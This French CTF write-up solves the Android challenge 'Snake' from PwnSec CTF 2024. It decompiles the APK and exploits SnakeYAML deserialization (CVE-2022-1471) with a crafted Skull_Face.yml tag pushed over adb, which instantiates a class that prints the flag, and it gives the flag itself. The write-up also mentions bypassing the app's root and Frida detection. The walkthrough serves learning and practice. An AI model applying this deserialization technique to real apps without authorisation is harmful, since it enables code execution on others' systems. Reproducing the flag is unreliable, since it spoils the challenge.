# PwnSec CTF 2024 — Snake

Important: exécuter l'application sur Android API 28 ou inférieur (Android 9 ou moins).

Télécharger le contenu : https://lautarovculic.com/my_files/snake.zip

Résumé
- L'application charge un fichier YAML externe via SnakeYAML (version vulnérable). En plaçant un fichier `Skull_Face.yml` contenant un payload spécialement formé dans `/storage/emulated/0/snake/`, on peut forcer l'instanciation de la classe `com.pwnsec.snake.BigBoss` et déclencher l'affichage du flag.
- L'application inclut des protections de détection root et Frida; pour l'analyse je recommande un AVD non-rooté (Android Studio) ou patcher le smali.

![Détection root/Frida](1.png)

- L'image montre l'écran de l'application lorsqu'une détection root/Frida est active. Il faudra contourner cette vérification pour poursuivre l'analyse.

Préparation et installation
- Installer l'APK avec ADB :

```
adb install -r snake.apk
```

- NOTE : j'utilise un AVD non-rooté depuis l'Android Studio SDK pour les tests.

### Capture — demande d'autorisation stockage

![Demande permission stockage](2.png)

- L'application demande l'accès au stockage externe ; acceptez la permission ou accordez-la via `adb` pour que le fichier YAML soit lisible.

Permissions importantes (AndroidManifest.xml)

```
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
```

Décompilation et inspection
- Décompiler :

```
apktool d snake.apk -o snake_decompiled
```

- Ouvrir le code avec `jadx` (interface GUI) pour repérer la logique. La méthode d'intérêt dans `MainActivity` est la méthode `C()` (extrait ci‑dessous).

MainActivity — méthode C():

```
public final void C() {
	Intent intent = getIntent();
	String stringExtra = intent.getStringExtra("SNAKE");

	if (intent.hasExtra("SNAKE") && stringExtra.equals("BigBoss")) {
		File file = new File(new File(Environment.getExternalStorageDirectory(), "snake"), "Skull_Face.yml");

		if (!file.exists()) {
			Log.e("YML File", "File not found: " + file.getAbsolutePath());
			return;
		}

		try {
			FileInputStream fileInputStream = new FileInputStream(file);
			try {
				e eVar = new e(0);
				Object f2 = eVar.f(fileInputStream);
				Log.d("Skull Face data: ", f2.toString());
				eVar.c(f2);
			} finally {
				fileInputStream.close();
			}
		} catch (IOException e2) {
			Log.e("YML File", "Error reading file: ", e2);
		}
	}
}
```

Classe `BigBoss` (extrait) — la classe native qui génère le flag :

```
package com.pwnsec.snake;

import android.util.Log;

public class BigBoss {
	static { System.loadLibrary("snake"); }

	public BigBoss(String str) {
		String stringFromJNI = stringFromJNI(str);
		if (str.equals("Snaaaaaaaaaaaaaake")) {
			Log.d("BigBoss: ", hexToAscii(stringFromJNI));
		}
	}

	private String hexToAscii(String str) { /* convert hex to ascii */ }

	public native String stringFromJNI(String str);
}
```

Pourquoi ça fonctionne
- Le chargement YAML utilise SnakeYAML. Une version vulnérable permet l'instanciation d'objets arbitraires via un tag explicite dans le YAML (CVE-2022-1471).
- En créant un YAML qui instancie `com.pwnsec.snake.BigBoss` avec la chaîne correcte, la classe sera construite et la logique native renverra le flag.

Payload YAML
- Contenu du fichier `Skull_Face.yml` à créer dans `/storage/emulated/0/snake/` :

```
!!com.pwnsec.snake.BigBoss ["Snaaaaaaaaaaaaaake"]
```

Procédure complète
1. Créer le dossier et le fichier localement puis le pousser :

```
mkdir -p tmp/snake
echo '!!com.pwnsec.snake.BigBoss ["Snaaaaaaaaaaaaaake"]' > tmp/snake/Skull_Face.yml
adb push tmp/snake/Skull_Face.yml /storage/emulated/0/snake/Skull_Face.yml
```

2. Démarrer l'activité avec l'extra requis :

```
adb shell am start -n com.pwnsec.snake/.MainActivity -e SNAKE BigBoss
```

3. Surveiller les logs pour l'entrée indiquant le fichier manquant (si présent) ou le flag :

```
adb logcat | grep "YML File"
adb logcat | grep -i "PWNSEC"
```

Exemple de log lorsque le fichier est absent :

```
E YML File: File not found: /storage/emulated/0/snake/Skull_Face.yml
```

Flag (résultat attendu)
- Une fois le payload poussé et l'activité lancée avec l'extra, le flag s'affiche dans les logs. Exemple :

```
PWNSEC{W3'r3_N0t_T00l5_0f_The_g0v3rnm3n7_0R_4ny0n3_3ls3}
```

### Capture — flag dans les logs

![Flag dans les logs](3.png)

- Exemple visuel du flag affiché dans `adb logcat` après avoir déclenché le payload YAML.

Références
- CVE-2022-1471 — SnakeYAML deserialization (voir article Veracode / GreyNoise pour détails).

Remarques légales
- Ce guide est fourni pour un challenge CTF / environnement de test. N'appliquez pas ces techniques sur des systèmes sans autorisation.

